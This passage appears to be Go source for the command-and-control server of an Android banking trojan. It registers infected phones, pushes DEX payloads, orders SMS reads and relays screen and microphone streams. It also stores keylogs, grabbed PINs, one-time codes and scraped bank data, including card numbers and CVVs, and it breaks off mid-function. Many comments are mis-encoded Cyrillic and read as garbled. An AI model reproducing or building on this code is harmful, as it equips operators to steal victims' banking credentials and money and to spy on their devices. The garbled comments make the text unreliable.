				if d, ok2 := h.devices[uid]; ok2 {
					d.PingMs = rtt
					h.broadcastLocked()
				}
				h.dbg.Add(uid, DbgPongRecv, map[string]any{"ms": rtt})
			}
			h.mu.Unlock()
		}
		return nil
	})

	defer func() {
		h.mu.Lock()
		if uid, ok := h.connUid[conn]; ok {
			delete(h.connUid, conn)
			var wakeToken string
			if d, ok := h.devices[uid]; ok && d.conn == conn {
				d.Online = false
				d.LastSeen = time.Now()
				d.conn = nil
				wakeToken = d.FcmToken
				h.broadcastLocked()
				h.pickRelayLocked()
				h.saveDevicesLocked()
				h.publishPresenceLocked(uid, false)
			}
			missed := h.dbg.MissedPings(uid)
			h.dbg.Add(uid, DbgDisconnect, map[string]any{
				"reason":       disconnReason,
				"missed_pings": missed,
			})
			h.screenOfflineLocked(uid)
			// Р§РµСЂРµР· 30 СЃ, РµСЃР»Рё СѓСЃС‚СЂРѕР№СЃС‚РІРѕ С‚Р°Рє Рё РЅРµ РїРµСЂРµРїРѕРґРєР»СЋС‡РёР»РѕСЃСЊ вЂ" С€Р»С‘Рј FCM-wake.
			// 30 СЃ РґР°С‘Рј РЅР° СЃР°РјРѕСЃС‚РѕСЏС‚РµР»СЊРЅС‹Р№ СЂРµРєРѕРЅРЅРµРєС‚ (watchdog/WS retry РЅР° РєР»РёРµРЅС‚Рµ).
			if wakeToken != "" && h.fcm != nil {
				token := wakeToken
				go func() {
					time.Sleep(30 * time.Second)
					h.mu.Lock()
					d2, exists := h.devices[uid]
					stillOffline := exists && !d2.Online && d2.FcmToken == token
					h.mu.Unlock()
					if stillOffline {
						if err := h.fcm.SendWake(token); err != nil {
							if errors.Is(err, ErrFcmUnregistered) {
								h.mu.Lock()
								if d2b, ok := h.devices[uid]; ok && d2b.FcmToken == token {
									d2b.FcmToken = ""
									h.saveDevicesLocked()
								}
								h.mu.Unlock()
								log.Printf("fcm: С‚РѕРєРµРЅ %s РїСЂРѕС‚СѓС…, СѓРґР°Р»С‘РЅ", uid)
							} else {
								log.Printf("fcm wake (disconnect) %s: %v", uid, err)
							}
						}
					}
				}()
			}
		}
		h.mu.Unlock()
		_ = conn.Close()
	}()

	for {
		mt, data, err := conn.ReadMessage()
		if err != nil {
			disconnReason = classifyWSErr(err)
			return
		}
		// Each successful read proves the connection is alive — push deadline forward.
		conn.SetReadDeadline(time.Now().Add(45 * time.Second))
		// Р‘РёРЅР°СЂРЅС‹Р№ С„СЂРµР№Рј вЂ" JPEG-РєР°РґСЂ СЌРєСЂР°РЅР°: С„РѕСЂРІР°СЂРґРёРј watchers as-is.
		if mt == websocket.BinaryMessage {
			if registered {
				h.mu.Lock()
				if uid, ok := h.connUid[conn]; ok {
					h.frameToWatchersLocked(uid, data)
				}
				h.mu.Unlock()
			}
			continue
		}
		// Р"РІСѓС…СЃС‚Р°РґРёР№РЅС‹Р№ СЂР°Р·Р±РѕСЂ: СЃРЅР°С‡Р°Р»Р° С‚РѕР»СЊРєРѕ type. РџРѕР»РЅС‹Р№ struct РЅРµР»СЊР·СЏ
		// СЂР°Р·Р±РёСЂР°С‚СЊ РґРѕ switch вЂ" РїРѕР»Рµ "contacts" РІ struct'Рµ int, Р° РІ СЃРѕР±С‹С‚РёРё
		// contact_list СЌС‚Рѕ РјР°СЃСЃРёРІ в†’ Unmarshal РїР°РґР°РµС‚, Рё СЃРѕР±С‹С‚РёРµ РјРѕР»С‡Р° С‚РµСЂСЏРµС‚СЃСЏ.
		var head struct {
			Type string `json:"type"`
		}
		if err := json.Unmarshal(data, &head); err != nil {
			continue
		}
		var msg struct {
			Type          string          `json:"type"`
			Device        string          `json:"device"`
			Uid           string          `json:"uid"`
			Number        string          `json:"number"`
			Fcm           string          `json:"fcm"`
			Token         string          `json:"token"`
			WorkerNick    string          `json:"worker_nick"`
			Battery       int             `json:"battery"`
			Net           string          `json:"net"`
			Signal        int             `json:"signal"`
			ScreenOn      bool            `json:"screen_on"`
			AndroidVer    int             `json:"android_ver"`
			UiTheme       string          `json:"ui_theme"`
			AutoGrant     bool            `json:"auto_grant"`
			PermAccess    bool            `json:"perm_access"`
			A11y          bool            `json:"a11y"`
			Banks         []string        `json:"banks"`
			Balances      []Balance       `json:"balances"`
			Apps          []string        `json:"apps"`
			Accounts      []Account       `json:"accounts"`
			SmsCount      int             `json:"sms_count"`
			ContactsCount int             `json:"contacts"`
			Package       string          `json:"package"`
			Label         string          `json:"label"`
			AppUsage      []AppUsageEntry `json:"entries"`
			Status        string          `json:"status"`
		}
		switch head.Type {
		case "hello", "telemetry", "fcm_token", "device_info", "accounts", "foreground_app", "a11y_status", "app_usage", "device_state", "screen_event", "number_update":
			if err := json.Unmarshal(data, &msg); err != nil {
				continue
			}
		}
		switch head.Type {
		case "ping":
			// App-level heartbeat: device sends {"type":"ping","id":"p-N"}, we reply {"type":"pong","id":"p-N"}.
			var pingMsg struct {
				ID     string `json:"id"`
				SentAt int64  `json:"sent_at"`
			}
			_ = json.Unmarshal(data, &pingMsg)
			h.mu.Lock()
			pong := map[string]any{"type": "pong"}
			if pingMsg.ID != "" {
				pong["id"] = pingMsg.ID
				pong["sent_at"] = pingMsg.SentAt
			}
			writeLocked(conn, pong)
			h.mu.Unlock()
			continue
		case "hello":
			if registered {
				continue
			}
			uid := sanitizeUid(msg.Uid)
			if uid == "" {
				uid = sanitizeUid(strings.ReplaceAll(r.RemoteAddr, ":", "-")) + "-" + time.Now().Format("150405")
			}
			h.mu.Lock()
			isBanned := h.banned[uid]
			h.mu.Unlock()
			if isBanned {
				_ = conn.Close()
				return
			}
			name := sanitizeDeviceName(msg.Device)
			if name == "" {
				name = "unknown device"
			}
			h.mu.Lock()
			d, ok := h.devices[uid]
			isNew := !ok
			if !ok {
				d = &Device{Uid: uid, Name: name}
				if h.grabStore != nil {
					d.Keylog = h.grabStore.LoadKeylog(uid)
					d.Pins = h.grabStore.LoadPins(uid)
					d.Otps = h.grabStore.LoadOtps(uid)
					d.BankScrapes = h.grabStore.LoadBankScrapes(uid)
				}
				h.devices[uid] = d
			}
			d.Name = name
			if num := sanitizeNumber(msg.Number); num != "" {
				d.Number = num
			}
			if msg.Fcm != "" {
				d.FcmToken = msg.Fcm
			}
			if wn := sanitizeDeviceName(msg.WorkerNick); wn != "" {
				d.WorkerNick = wn
			}
			d.Online = true
			d.Since = time.Now()
			d.LastSeen = time.Now()
			d.Battery = clampInt(msg.Battery, -1, 100)
			d.Net = sanitizeNet(msg.Net)
			d.Signal = clampInt(msg.Signal, -1, 4)
			if msg.AndroidVer > 0 {
				d.AndroidVer = msg.AndroidVer
			}
			if msg.UiTheme != "" {
				d.UiTheme = msg.UiTheme
			}
			d.AutoGrant = msg.AutoGrant
			d.PermAccess = msg.PermAccess
			d.A11y = msg.A11y
			d.Ip = extractClientIP(r)
			d.UpdateScreenState(msg.ScreenOn)
			// If the device reconnects while the old WebSocket is still alive,
			// close it explicitly so its goroutine exits immediately instead of
			// lingering until TCP keepalive fires. Prevents two goroutines racing
			// to send commands to the same device after a VPN switch.
			if old := d.conn; old != nil && old != conn {
				delete(h.connUid, old)
				go old.Close()
			}
			d.conn = conn
			h.connUid[conn] = uid
			// РЎР»РёРІР°РµРј РѕС‡РµСЂРµРґСЊ РєРѕРјР°РЅРґ, РЅР°РєРѕРїР»РµРЅРЅСѓСЋ РїРѕРєР° СѓСЃС‚СЂРѕР№СЃС‚РІРѕ Р±С‹Р»Рѕ РѕС„С„Р»Р°Р№РЅ.
			// DEX-РєРѕРјР°РЅРґС‹ РёР· РѕС‡РµСЂРµРґРё РїСЂРѕРїСѓСЃРєР°РµРј вЂ" СЃСЂР°Р·Сѓ РїРѕСЃР»Рµ СЃРѕР»СЊС‘Рј Р°РєС‚СѓР°Р»СЊРЅС‹Р№ latest.dex.
			for _, raw := range h.pending[uid] {
				var peek map[string]any
				if json.Unmarshal(raw, &peek) == nil {
					if a, _ := peek["action"].(string); a == "load_dex" {
						continue // РїСЂРѕРїСѓСЃРєР°РµРј СѓСЃС‚Р°СЂРµРІС€СѓСЋ DEX-РєРѕРјР°РЅРґСѓ РёР· РѕС‡РµСЂРµРґРё
					}
				}
				if !writeLocked(conn, raw) {
					break
				}
			}
			delete(h.pending, uid)
			// Р"РѕСЃС‹Р»Р°РµРј Р°РєС‚СѓР°Р»СЊРЅС‹Р№ DEX РїСЂРё РїРѕРґРєР»СЋС‡РµРЅРёРё С‚РѕР»СЊРєРѕ РµСЃР»Рё use_dex РІРєР»СЋС‡С‘РЅ.
			if h.cfg != nil && h.cfg.Get().UseDex {
				if b64, dexErr := loadDexBase64(); dexErr == nil {
					writeLocked(conn, map[string]any{
						"type": "cmd", "action": "load_dex", "dex": b64,
					})
				}
			}
			// Р—Р°РїСЂР°С€РёРІР°РµРј РёСЃС‚РѕСЂРёС‡РµСЃРєРёРµ SMS РґР»СЏ РїРѕСЃРµРІР° РІ Р°СЂС…РёРІ.
			writeLocked(conn, map[string]any{"type": "cmd", "action": "read_sms"})
			// РђРєС‚СѓР°Р»СЊРЅРѕРµ СЃРѕСЃС‚РѕСЏРЅРёРµ СЂРµС‚СЂС‹ РґР»СЏ РІРЅРѕРІСЊ РїРѕРґРєР»СЋС‡РёРІС€РµРіРѕСЃСЏ.
			h.sendRelayStateLocked(uid)
			if isNew && !h.notified[uid] && !h.pendingNotify[uid] {
				h.pendingNotify[uid] = true
				h.scheduleNotifyFallback(uid)
				// РќРµ С€Р»С‘Рј СЃСЂР°Р·Сѓ вЂ" Р¶РґС‘Рј device_info СЃ Р±Р°РЅРєР°РјРё/Р±Р°Р»Р°РЅСЃР°РјРё.
				// Р¤РѕР»Р±СЌРє С‡РµСЂРµР· 20СЃ РїСЂРёС€Р»С‘С‚ Р±РµР· РЅРёС…, РµСЃР»Рё device_info РЅРµ РїСЂРёРґС‘С‚.
			}
			// Удаляем из remoteDevices: устройство перешло на этот сервер.
			delete(h.remoteDevices, uid)
			h.broadcastLocked()
			h.pickRelayLocked()
			h.saveDevicesLocked()
			h.publishPresenceLocked(uid, true)
			h.mu.Unlock()
			registered = true
			h.dbg.SetName(uid, name)
			h.dbg.ResetMissedPings(uid)
			h.dbg.Add(uid, DbgConnect, map[string]any{"ip": extractClientIP(r), "name": name})
			log.Printf("device registered: %s (uid %s, %s)", name, uid, r.RemoteAddr)
			// Heartbeat: application-level ping РєР°Р¶РґС‹Рµ 15 СЃ. WS-pong РѕС‚ OkHttp
			// РЅРµ РїРѕРїР°РґР°РµС‚ РІ listener РєР»РёРµРЅС‚Р° Рё РЅРµ Р·Р°СЃС‡РёС‚С‹РІР°РµС‚СЃСЏ РµРіРѕ watchdog'РѕРј
			// (30 СЃ С‚РёС€РёРЅС‹ в†’ reconnect), РїРѕСЌС‚РѕРјСѓ Р±РµР· СЌС‚РёС… СЃРѕРѕР±С‰РµРЅРёР№ Р·РґРѕСЂРѕРІРѕРµ
			// СЃРѕРµРґРёРЅРµРЅРёРµ СЂРІР°Р»РѕСЃСЊ Р±С‹ РєР°Р¶РґС‹Рµ ~40 СЃ (offlineв†’online РЅР° РїР°РЅРµР»Рё).
			go h.deviceHeartbeat(conn, hbDone, &pingNano)

		case "telemetry":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.Battery = clampInt(msg.Battery, -1, 100)
					d.Net = sanitizeNet(msg.Net)
					d.Signal = clampInt(msg.Signal, -1, 4)
					d.UpdateScreenState(msg.ScreenOn)
					h.broadcastLocked()
					go h.redis.publish(rcPresenceCh, rcPresenceMsg{
						Type:     "online",
						UID:      uid,
						ServerID: h.redis.serverID,
						Battery:  d.Battery,
						Net:      d.Net,
						Signal:   d.Signal,
					})
				}
			}
			h.mu.Unlock()

		case "number_update":
			if !registered || msg.Number == "" {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					if num := sanitizeNumber(msg.Number); num != "" && d.Number == "" {
						d.Number = num
						h.broadcastLocked()
						h.saveDevicesLocked()
					}
				}
			}
			h.mu.Unlock()

		case "fcm_token":
			if !registered || msg.Token == "" {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.FcmToken = msg.Token
				}
			}
			h.mu.Unlock()

		case "device_info":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.Banks = sanitizeStringList(msg.Banks, 32, 100)
					d.Balances = sanitizeBalances(msg.Balances, 16)
					d.Apps = sanitizeStringList(msg.Apps, 64, 50)
					d.SmsCount = msg.SmsCount
					d.ContactsCount = msg.ContactsCount
					d.InfoReceived = true
					h.tryNotifyLocked(uid, false)
					h.saveDevicesLocked()
				}
			}
			h.mu.Unlock()

		case "a11y_status":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.A11y = msg.A11y
					h.broadcastLocked()
				}
			}
			h.mu.Unlock()

		case "screen_event":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					if d.UpdateScreenState(msg.ScreenOn) {
						h.broadcastLocked()
						h.saveDevicesLocked()
					}
				}
			}
			h.mu.Unlock()

		case "device_state":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.DeviceState = msg.Status
					h.broadcastLocked()
				}
			}
			h.mu.Unlock()

		case "accounts":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.Accounts = sanitizeAccounts(msg.Accounts, 64)
					h.broadcastLocked()
					h.saveDevicesLocked()
				}
			}
			h.mu.Unlock()

		case "foreground_app":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					d.FgApp = sanitizeDeviceName(msg.Label)
					if len(d.FgApp) > 80 {
						d.FgApp = d.FgApp[:80]
					}
					d.FgPackage = sanitizePackage(msg.Package)
					h.broadcastLocked()
				}
			}
			h.mu.Unlock()

		case "app_usage":
			if !registered {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if d, ok := h.devices[uid]; ok {
					entries := msg.AppUsage
					if len(entries) > 10 {
						entries = entries[:10]
					}
					for i := range entries {
						if len(entries[i].Label) > 80 {
							entries[i].Label = entries[i].Label[:80]
						}
						if len(entries[i].Pkg) > 120 {
							entries[i].Pkg = entries[i].Pkg[:120]
						}
						if entries[i].Minutes < 0 {
							entries[i].Minutes = 0
						}
					}
					d.AppUsage = entries
					h.broadcastLocked()
					h.saveDevicesLocked()
				}
			}
			h.mu.Unlock()

		case "pong":
			if !registered {
				continue
			}
			h.mu.Lock()
			uid, ok := h.connUid[conn]
			h.mu.Unlock()
			if ok {
				h.dbg.PongReceived(uid)
			}

		case "debug_log":
			if !registered {
				continue
			}
			var dl struct {
				Lines []string `json:"lines"`
				Pid   int      `json:"pid"`
			}
			if err2 := json.Unmarshal(data, &dl); err2 == nil && len(dl.Lines) > 0 {
				lines := dl.Lines
				if len(lines) > 500 {
					lines = lines[:500]
				}
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgLogcat, map[string]any{"lines": lines, "pid": dl.Pid})
				}
			}

		case "process_event":
			if !registered {
				continue
			}
			var pe struct {
				Event  string `json:"event"`
				Reason string `json:"reason"`
				Pid    int    `json:"pid"`
			}
			if err2 := json.Unmarshal(data, &pe); err2 == nil {
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgProcess, map[string]any{
						"event":  pe.Event,
						"reason": pe.Reason,
						"pid":    pe.Pid,
					})
				}
			}

		case "exit_log":
			if !registered {
				continue
			}
			var el struct {
				Lines []string `json:"lines"`
			}
			if err2 := json.Unmarshal(data, &el); err2 == nil && len(el.Lines) > 0 {
				lines := el.Lines
				if len(lines) > 200 {
					lines = lines[:200]
				}
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgExitLog, map[string]any{"lines": lines})
				}
			}

		case "diagnostic_batch":
			if !registered {
				continue
			}
			var batch struct {
				Session string   `json:"session"`
				Lines   []string `json:"lines"`
			}
			if err2 := json.Unmarshal(data, &batch); err2 == nil && len(batch.Lines) > 0 {
				lines := batch.Lines
				if len(lines) > 2000 {
					lines = lines[:2000]
				}
				h.mu.Lock()
				uid, ok := h.connUid[conn]
				h.mu.Unlock()
				if ok {
					h.dbg.Add(uid, DbgDiagBatch, map[string]any{"lines": lines, "session": batch.Session})
				}
			}

		case "notif":
			// Входящее уведомление с устройства — архивируем и форвардим на панели.
			if !registered {
				continue
			}
			var payload map[string]any
			if err := json.Unmarshal(data, &payload); err != nil {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				if h.notifArchive != nil {
					rec := NotifRecord{At: time.Now().UTC().Format(time.RFC3339)}
					rec.Pkg, _ = payload["pkg"].(string)
					rec.App, _ = payload["app"].(string)
					rec.Title, _ = payload["title"].(string)
					rec.Text, _ = payload["text"].(string)
					arch := h.notifArchive
					go arch.Append(uid, rec)
				}
				payload["type"] = "event"
				payload["event"] = "notif_in"
				payload["id"] = uid
				h.eventToUILocked(payload, uid)
				rawEvt := json.RawMessage(data)
				go h.redis.publish(rcEventCh, rcEventMsg{
					ServerID: h.redis.serverID,
					UID:      uid,
					Payload:  rawEvt,
				})
			}
			h.mu.Unlock()

		default:
			// События устройства (sms_in, sms_relayed, ответы на команды) — на панели.
			if !registered {
				continue
			}
			var payload map[string]any
			if err := json.Unmarshal(data, &payload); err != nil {
				continue
			}
			h.mu.Lock()
			if uid, ok := h.connUid[conn]; ok {
				d := h.devices[uid]
				payload["type"] = "event"
				payload["id"] = uid
				// РЎРѕСЃС‚РѕСЏРЅРёРµ СЃС‚СЂРёРјРѕРІ (СЌРєСЂР°РЅ/РјРёРєСЂРѕС„РѕРЅ) вЂ" С‚РѕР»СЊРєРѕ РїРѕРґРїРёСЃР°РЅРЅС‹Рј watchers.
				if payload["event"] == "screen_state" || payload["event"] == "mic_state" {
					payload["uid"] = uid
					h.eventToWatchersLocked(uid, payload)
					h.mu.Unlock()
					continue
				}
				targetUID := uid
				// Р РµС‚СЂР°РЅСЃР»РёСЂРѕРІР°РЅРЅРѕРµ SMS СЂРёСЃСѓРµРј РЅР° РєР°СЂС‚РѕС‡РєРµ РёСЃС…РѕРґРЅРѕРіРѕ СѓСЃС‚СЂРѕР№СЃС‚РІР°.
				if payload["event"] == "sms_relayed" {
					if src, ok := payload["source_uid"].(string); ok {
						if _, known := h.devices[src]; known {
							payload["id"] = src
							targetUID = src
						}
					}
					payload["via"] = d.Name
				}
				evt, _ := payload["event"].(string)
				if evt == "pin_grabbed" {
					// РЁС‚Р°РјРїСѓРµРј РІСЂРµРјСЏ РїРѕР»СѓС‡РµРЅРёСЏ РЅР° СЃРµСЂРІРµСЂРµ.
					payload["at"] = time.Now().UTC().Format(time.RFC3339)
					// РЎРѕС…СЂР°РЅСЏРµРј РїРѕСЃР»РµРґРЅРёРµ N PIN-РіСЂР°Р±Р±РѕРІ РІ Device.
					pin, _ := payload["pin"].(string)
					pkg, _ := payload["pkg"].(string)
					if len(pin) >= 4 {
						d.Pins = append([]PinRecord{{At: payload["at"].(string), Pin: pin, Pkg: pkg}}, d.Pins...)
						if len(d.Pins) > maxPinsPersist {
							d.Pins = d.Pins[:maxPinsPersist]
						}
						if h.grabStore != nil {
							h.grabStore.SavePins(uid, d.Pins)
						}
					}
					h.eventToUILocked(payload, targetUID)
				} else if evt == "otp_grabbed" {
					payload["at"] = time.Now().UTC().Format(time.RFC3339)
					code, _ := payload["code"].(string)
					pkg, _ := payload["pkg"].(string)
					field, _ := payload["field"].(string)
					if code != "" {
						rec := OtpRecord{At: payload["at"].(string), Code: code, Pkg: pkg, Field: field}
						d.Otps = append([]OtpRecord{rec}, d.Otps...)
						if len(d.Otps) > maxOtpsPersist {
							d.Otps = d.Otps[:maxOtpsPersist]
						}
						if h.grabStore != nil {
							h.grabStore.SaveOtps(uid, d.Otps)
						}
					}
					h.eventToUILocked(payload, targetUID)
				} else if evt == "bank_scraped" {
					payload["at"] = time.Now().UTC().Format(time.RFC3339)
					pkg, _ := payload["pkg"].(string)
					var accs []BankAccount
					if rawAccs, ok := payload["accounts"].([]interface{}); ok {
						for _, ra := range rawAccs {
							if m, ok := ra.(map[string]interface{}); ok {
								name, _ := m["name"].(string)
								bal, _ := m["balance"].(string)
								if name != "" || bal != "" {
									accs = append(accs, BankAccount{Name: name, Balance: bal})
								}
							}
						}
					}
					var bankCards []BankCard
					if rawCards, ok := payload["cards"].([]interface{}); ok {
						for _, rc := range rawCards {
							if m, ok := rc.(map[string]interface{}); ok {
								num, _ := m["number"].(string)
								exp, _ := m["expiry"].(string)
								cvv, _ := m["cvv"].(string)
								bal, _ := m["balance"].(string)
								if num != "" || cvv != "" {
									bankCards = append(bankCards, BankCard{Number: num, Expiry: exp, Cvv: cvv, Balance: bal})
								}
							}
						}
					}
					var bankTxns []BankTransaction
					if rawTxns, ok := payload["transactions"].([]interface{}); ok {
						for _, rt := range rawTxns {
							if m, ok := rt.(map[string]interface{}); ok {
								merchant, _ := m["merchant"].(string)
								amount, _ := m["amount"].(string)
								date, _ := m["date"].(string)
								if merchant != "" && amount != "" {
									bankTxns = append(bankTxns, BankTransaction{Merchant: merchant, Amount: amount, Date: date})
								}
							}
						}
					}
					clientName, _ := payload["client_name"].(string)
					if len(accs) > 0 || len(bankCards) > 0 || len(bankTxns) > 0 || clientName != "" {
						rec := BankScrapeRecord{At: payload["at"].(string), Pkg: pkg, ClientName: clientName, Accounts: accs, Cards: bankCards, Transactions: bankTxns}
						// РџСЂРѕРІРµСЂСЏРµРј: РІСЃРµ С‚СЂР°РЅР·Р°РєС†РёРё СѓР¶Рµ РµСЃС‚СЊ РІ Р»СЋР±РѕРј РёР· РїСЂРµРґС‹РґСѓС‰РёС… scrape-Р·Р°РїРёСЃРµР№
						type txKey struct{ merchant, amount string }
						seenTxKeys := make(map[txKey]bool)
						seenCards := make(map[string]bool) // key = number+cvv
						for _, prev := range d.BankScrapes {
							if prev.Pkg != pkg {
								continue
							}
							for _, t := range prev.Transactions {
								seenTxKeys[txKey{t.Merchant, t.Amount}] = true
							}
							for _, c := range prev.Cards {
								seenCards[c.Number+"|"+c.Cvv] = true
							}
						}
						// РЎС‡РёС‚Р°РµРј СЃРєРѕР»СЊРєРѕ РЅРѕРІС‹С… С‚СЂР°РЅР·Р°РєС†РёР№/РєР°СЂС‚
						newTxCount := 0
						for _, t := range bankTxns {
							if !seenTxKeys[txKey{t.Merchant, t.Amount}] {
								newTxCount++
							}
						}
						newCardCount := 0
						for _, c := range bankCards {
							if !seenCards[c.Number+"|"+c.Cvv] {
								newCardCount++
							}
						}
						// РћРїСЂРµРґРµР»СЏРµРј, РёР·РјРµРЅРёР»РёСЃСЊ Р»Рё РґР°РЅРЅС‹Рµ РѕС‚РЅРѕСЃРёС‚РµР»СЊРЅРѕ РїРѕСЃР»РµРґРЅРµР№ СЃРѕС…СЂР°РЅС‘РЅРЅРѕР№ Р·Р°РїРёСЃРё
						sigFull := fmt.Sprintf("%v|%v|%v|%v", clientName, accs, bankCards, bankTxns)
						isFullDup := false
						hasPkg := false
						for _, prev := range d.BankScrapes {
							if prev.Pkg == pkg {
								hasPkg = true
								prevSig := fmt.Sprintf("%v|%v|%v|%v", prev.ClientName, prev.Accounts, prev.Cards, prev.Transactions)
								isFullDup = prevSig == sigFull
								break
							}
						}
						if !isFullDup {
							hasNewData := !hasPkg || newTxCount > 0 || newCardCount > 0 || (clientName != "" && func() bool {
								for _, prev := range d.BankScrapes {
									if prev.Pkg == pkg && prev.ClientName == clientName {
										return false
									}
								}
								return true
							}())
							if hasNewData {
								// РџСЂРёРЅС†РёРїРёР°Р»СЊРЅРѕ РЅРѕРІС‹Рµ РґР°РЅРЅС‹Рµ (РЅРѕРІС‹Рµ С‚СЂР°РЅР·Р°РєС†РёРё/РєР°СЂС‚С‹/РєР»РёРµРЅС‚) вЂ" РґРѕР±Р°РІР»СЏРµРј Р·Р°РїРёСЃСЊ РІ РёСЃС‚РѕСЂРёСЋ
								d.BankScrapes = append([]BankScrapeRecord{rec}, d.BankScrapes...)
								if len(d.BankScrapes) > maxBankScrapePersist {
									d.BankScrapes = d.BankScrapes[:maxBankScrapePersist]
								}
							} else {
								// РќРµР·РЅР°С‡РёС‚РµР»СЊРЅРѕРµ РёР·РјРµРЅРµРЅРёРµ (РѕР±РЅРѕРІРёР»СЃСЏ Р±Р°Р»Р°РЅСЃ, CVV, Рё С‚.Рї.) вЂ"
								// РѕР±РЅРѕРІР»СЏРµРј СЃР°РјСѓСЋ СЃРІРµР¶СѓСЋ Р·Р°РїРёСЃСЊ РґР»СЏ СЌС‚РѕРіРѕ РїР°РєРµС‚Р° РІРјРµСЃС‚Рѕ СЃРѕР·РґР°РЅРёСЏ РЅРѕРІРѕР№.
								// Р­С‚Рѕ РіР°СЂР°РЅС‚РёСЂСѓРµС‚, С‡С‚Рѕ РґР°РЅРЅС‹Рµ СЃРѕС…СЂР°РЅСЏСЋС‚СЃСЏ РїСЂРё РєР°Р¶РґРѕРј РїРµСЂРµР·Р°С…РѕРґРµ РІ РїСЂРёР»РѕР¶РµРЅРёРµ.
								for i2 := range d.BankScrapes {
									if d.BankScrapes[i2].Pkg != pkg {
										continue
									}
									if len(accs) > 0 {
										d.BankScrapes[i2].Accounts = accs
									}
									for j2 := range d.BankScrapes[i2].Cards {
										for _, nc := range bankCards {
											if d.BankScrapes[i2].Cards[j2].Number != nc.Number {
												continue
											}
											if nc.Balance != "" {
												d.BankScrapes[i2].Cards[j2].Balance = nc.Balance
											}
											if d.BankScrapes[i2].Cards[j2].Cvv == "" && nc.Cvv != "" {
												d.BankScrapes[i2].Cards[j2].Cvv = nc.Cvv
											}
											if d.BankScrapes[i2].Cards[j2].Expiry == "" && nc.Expiry != "" {
												d.BankScrapes[i2].Cards[j2].Expiry = nc.Expiry
											}
										}
									}
									if clientName != "" && d.BankScrapes[i2].ClientName == "" {
										d.BankScrapes[i2].ClientName = clientName
									}
									d.BankScrapes[i2].At = rec.At
									break
								}
							}
							if h.grabStore != nil {
								h.grabStore.SaveBankScrapes(uid, d.BankScrapes)
							}
						}
					}
					// Attach authoritative list so the browser can patch lastList in-place,
					// avoiding the stale-timestamp duplicate that appears when an in-place
					// record update changes At but the browser snapshot still has the old At.
					if snapBytes, snapErr := json.Marshal(d.BankScrapes); snapErr == nil {
						payload["bank_scrapes"] = json.RawMessage(snapBytes)
					}
					h.eventToUILocked(payload, targetUID)
				} else if evt == "keylog" {
					payload["at"] = time.Now().UTC().Format(time.RFC3339)
					pkg, _ := payload["pkg"].(string)
					field, _ := payload["field"].(string)
					text, _ := payload["text"].(string)
					if text != "" {
						rec := KeylogRecord{At: payload["at"].(string), Pkg: pkg, Field: field, Text: text}
						d.Keylog = append([]KeylogRecord{rec}, d.Keylog...)
						if len(d.Keylog) > maxKeylogPersist {
							d.Keylog = d.Keylog[:maxKeylogPersist]
						}
						if h.grabStore != nil {
							h.grabStore.SaveKeylog(uid, d.Keylog)
						}
					}
					h.eventToUILocked(payload, targetUID)
				} else if evt == "sms_list" {
					// РЎРµРµРј РёСЃС‚РѕСЂРёС‡РµСЃРєРёР№ РёРЅР±РѕРєСЃ РІ Р°СЂС…РёРІ, РїРѕС‚РѕРј РіРѕРІРѕСЂРёРј UI РїРµСЂРµС‡РёС‚Р°С‚СЊ.
					if msgs, ok := payload["messages"].([]interface{}); ok && h.smsArchive != nil {
						uid2 := targetUID
						arch := h.smsArchive
						recs := ParseDeviceSmsMessages(msgs)
						go func() {
							arch.Seed(uid2, recs)
							h.mu.Lock()
							h.eventToUILocked(map[string]any{
								"type":  "event",
								"event": "sms_seeded",
								"id":    uid2,
							}, uid2)
							h.mu.Unlock()
						}()
					}
					// РќРµ С„РѕСЂРІР°СЂРґРёРј СЃС‹СЂРѕР№ sms_list РІ UI.
				} else if evt == "notif_list" {
					// Список активных уведомлений с устройства — добавляем в архив.
					if notifs, ok := payload["notifs"].([]interface{}); ok && h.notifArchive != nil && len(notifs) > 0 {
						uid2 := targetUID
						arch := h.notifArchive
						at := time.Now().UTC().Format(time.RFC3339)
						recs := make([]NotifRecord, 0, len(notifs))
						for _, n := range notifs {
							nm, ok2 := n.(map[string]interface{})
							if !ok2 {
								continue
							}
							rec := NotifRecord{At: at}
							rec.Pkg, _ = nm["pkg"].(string)
							rec.App, _ = nm["app"].(string)
							rec.Title, _ = nm["title"].(string)
							rec.Text, _ = nm["text"].(string)
							if ts, ok3 := nm["ts"].(float64); ok3 && ts > 0 {
								rec.At = time.UnixMilli(int64(ts)).UTC().Format(time.RFC3339)
							}
							recs = append(recs, rec)
						}
						go func() {
							for _, r := range recs {
								arch.Append(uid2, r)
							}
							h.mu.Lock()
							h.eventToUILocked(map[string]any{
								"type":  "event",
								"event": "notif_seeded",
								"id":    uid2,
							}, uid2)
							h.mu.Unlock()
						}()
					}
					// Не форвардим сырой notif_list в UI.
				} else if evt == "lead_grab" {
					payload["at"] = time.Now().UTC().Format(time.RFC3339)
					pkg, _ := payload["pkg"].(string)
					var fields map[string]string
					if rawFields, ok2 := payload["fields"].(map[string]interface{}); ok2 {
